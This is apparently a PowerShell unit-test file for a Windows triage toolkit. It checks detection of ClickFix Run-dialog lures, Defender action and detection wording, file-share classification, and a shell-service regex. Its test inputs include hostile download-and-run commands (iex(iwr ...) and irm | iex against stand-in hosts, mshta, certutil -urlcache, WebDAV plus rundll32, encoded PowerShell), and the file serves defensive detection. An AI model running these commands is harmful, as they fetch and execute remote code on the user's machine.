<#
    TATAR Triage Toolkit - ClickFix and Defender action unit tests (Windows only).

    Test-RunDialogDownloadRun says whether a command typed into Win+R downloads
    and runs code (a ClickFix lure); Get-DefenderActionName reads a Defender
    1117 action from its name, or from its number when the name arrives as an
    unresolved %%NNN reference. Both came from one machine in ordinary use.

    Run from the repo root: powershell -NoProfile -File tests\Test-ClickFix.ps1
    Exit code: 0 = all cases passed, 1 = at least one failed.
#>
#Requires -Version 5.1
param([string]$Collector = (Join-Path $PSScriptRoot '..\Tatar.ps1'))
$ErrorActionPreference = 'Stop'
$pass = 0; $fail = 0
$src = [IO.File]::ReadAllText($Collector)
foreach ($fn in @('Test-RunDialogDownloadRun','Get-DefenderActionName','Get-DefenderDetectionSuffix','Test-UsuallyNormal','Test-RunMruPlainShare')) {
    $st = $src.IndexOf("function $fn")
    if ($st -lt 0) { Write-Host "FAIL  $fn not found" -ForegroundColor Red; exit 1 }
    $d = 0; $i = $src.IndexOf('{', $st)
    while ($i -lt $src.Length) { if ($src[$i] -eq '{') { $d++ } elseif ($src[$i] -eq '}') { $d--; if ($d -eq 0) { break } }; $i++ }
    Invoke-Expression $src.Substring($st, $i - $st + 1)
}
Write-Host ("Lifted {0} from {1}" -f (@('Test-RunDialogDownloadRun','Get-DefenderActionName','Get-DefenderDetectionSuffix','Test-UsuallyNormal','Test-RunMruPlainShare') -join ', '), (Split-Path $Collector -Leaf)); Write-Host ''
function Check { param([string]$L, $Got, $Want)
    if ("$Got" -eq "$Want") { $script:pass++; Write-Host "  PASS  $L" -ForegroundColor Green }
    else { $script:fail++; Write-Host "  FAIL  $L  expected [$Want], got [$Got]" -ForegroundColor Red } }

# ---- Run dialog: download and run (High) --------------------------------
Check 'iex(iwr ...) as seen on a real machine'   (Test-RunDialogDownloadRun 'powershell iex(iwr cloudcheckic.example/check -UseBasicParsing)') $true
Check 'irm | iex'                                 (Test-RunDialogDownloadRun 'powershell -w h -c "irm https://x.example/a | iex"') $true
Check 'Invoke-Expression + DownloadString'        (Test-RunDialogDownloadRun 'powershell Invoke-Expression (New-Object Net.WebClient).DownloadString(''http://x/a'')') $true
Check 'mshta with a URL'                          (Test-RunDialogDownloadRun 'mshta https://x.example/verify.hta') $true
Check 'WebDAV over SSL, then rundll32'            (Test-RunDialogDownloadRun 'cmd /c pushd \\abc.example.xyz@SSL\0b3f & rundll32 pf.ch,#1') $true
Check 'certutil -urlcache'                        (Test-RunDialogDownloadRun 'certutil -urlcache -split -f http://x/a.exe a.exe') $true
Check 'encoded PowerShell'                        (Test-RunDialogDownloadRun 'powershell -enc SQBFAFgAIAAoAGkAdwByACAAeAApAA==') $true
# ---- Run dialog: ordinary administration (stays Review) -----------------
Check 'powershell alone'                          (Test-RunDialogDownloadRun 'powershell') $false
Check 'cmd'                                       (Test-RunDialogDownloadRun 'cmd') $false
Check 'a UNC share'                               (Test-RunDialogDownloadRun '\\fileserver\share') $false
Check 'iwr without iex (download only)'           (Test-RunDialogDownloadRun 'powershell iwr https://x/a -OutFile a.zip') $false
Check 'a URL in the Run dialog'                   (Test-RunDialogDownloadRun 'https://example.com') $false
Check 'empty'                                     (Test-RunDialogDownloadRun '') $false
# ---- Defender action ------------------------------------------------------
Check 'a resolved name is kept'                   (Get-DefenderActionName 'Quarantine' '2') 'Quarantine'
Check '%%809 is read from the Action ID'          (Get-DefenderActionName '%%809' '6') 'Allow'
Check 'Remove by ID'                              (Get-DefenderActionName '' '3') 'Remove'
Check 'Block by ID'                               (Get-DefenderActionName '%%887' '10') 'Block'
Check 'No action by ID'                           (Get-DefenderActionName '%%809' '9') 'No action'
Check 'unresolved with an unknown ID'             (Get-DefenderActionName '%%809' '77') 'unresolved (%%809)'
Check 'nothing at all'                            (Get-DefenderActionName '' '') ''

# ---- Defender: a detection that had already run is not "usually normal" ----
$m = 'Microsoft Defender detected Trojan:Win32/AgentTesla!ml' + (Get-DefenderDetectionSuffix -Stopped $true -Unknown $false -CmdLine $false -Path 'F:\x\Crack\Patch.exe; pid:14364,ProcessStart:133495273844300855')
Check 'stopped while running: says so'            ($m -like '*already running') $true
Check 'stopped while running: needs attention'    (Test-UsuallyNormal -Severity 'Review' -Message $m) $false
$m = 'Microsoft Defender detected Behavior:Win32/X' + (Get-DefenderDetectionSuffix -Stopped $true -Unknown $false -CmdLine $false -Path 'process: C:\Windows\SysWOW64\rundll32.exe, pid:6180:1; C:\a.lnk')
Check 'a process: item counts as running'         (Test-UsuallyNormal -Severity 'Review' -Message $m) $false
$m = 'Microsoft Defender detected Worm:Win32/X' + (Get-DefenderDetectionSuffix -Stopped $false -Unknown $true -CmdLine $false -Path 'C:\a.exe; pid:1')
Check 'running, action not on record: attention'  (Test-UsuallyNormal -Severity 'Review' -Message $m) $false
$m = 'Microsoft Defender detected Worm:Win32/X' + (Get-DefenderDetectionSuffix -Stopped $true -Unknown $false -CmdLine $false -Path 'C:\Users\a\Downloads\x.exe')
Check 'a file stopped before it ran: usually normal' (Test-UsuallyNormal -Severity 'Review' -Message $m) $true
$m = 'Microsoft Defender detected Worm:Win32/X' + (Get-DefenderDetectionSuffix -Stopped $false -Unknown $true -CmdLine $false -Path 'C:\Users\a\Downloads\x.exe')
Check 'old file, action not on record: usually normal' (Test-UsuallyNormal -Severity 'Review' -Message $m) $true
Check 'a command line keeps its own wording'      (Get-DefenderDetectionSuffix -Stopped $true -Unknown $false -CmdLine $true -Path 'pid:1') '; it stopped a command line that had already started'

# ---- Run dialog: a plain share is office work, not a lead ----
Check 'a file server by name'                     (Test-RunMruPlainShare '\\akh-main-fs') $true
Check 'a share on an IP address'                  (Test-RunMruPlainShare '\\10.0.13.254') $true
Check 'a folder on a share'                       (Test-RunMruPlainShare '\\akh-main-fs\Altainkhuder-Public') $true
Check 'a host name that ends in .com'             (Test-RunMruPlainShare '\\files.example.com\docs\') $true
Check 'WebDAV over SSL is not plain'              (Test-RunMruPlainShare '\\abc.example.xyz@SSL\0b3f') $false
Check 'a program on a share is not plain'         (Test-RunMruPlainShare '\\10.0.0.5\tools\run.exe') $false
Check 'a script on a share is not plain'          (Test-RunMruPlainShare '\\srv\s\a.ps1') $false
Check 'a command with a share is not plain'       (Test-RunMruPlainShare 'cmd /c pushd \\srv\s & x') $false

# ---- Event 7045: a service image that is a shell ----
$l7045 = @($src -split "`n" | Where-Object { $_ -match '^\s*\$shellRx = ' })[0]
$rx7045 = if ($l7045) { $t = $l7045.Trim(); $t.Substring($t.IndexOf("'") + 1, $t.LastIndexOf("'") - $t.IndexOf("'") - 1) -replace "''", "'" } else { '' }
Check '7045 shell rule found in the collector'      ([bool]$rx7045) $true
Check 'cmd.exe alone is a shell (EVTX-ATTACK-SAMPLES)' ('cmd.exe' -match $rx7045) $true
Check '"C:\Windows\System32\cmd.exe" alone is a shell' ('"C:\Windows\System32\cmd.exe"' -match $rx7045) $true
Check 'cmd /c still is'                             ('cmd.exe /c whoami' -match $rx7045) $true
Check 'a real service binary is not'                ('C:\Windows\System32\svchost.exe -k netsvcs' -match $rx7045) $false
Check 'a name that only contains cmd is not'        ('C:\Program Files\cmdtool\svc.exe' -match $rx7045) $false

# ---- Event 104 / 1102: only the event log service means "log cleared" ----
Check '104 and 1102 are read from Microsoft-Windows-Eventlog only' ($src.Contains('if ($id -in @(''104'',''1102'')) { $fh[''ProviderName''] = ''Microsoft-Windows-Eventlog'' }')) $true

Write-Host ''
Write-Host ("clickfix and defender action: {0} passed, {1} failed" -f $pass, $fail)
if ($fail -gt 0) { exit 1 }; exit 0
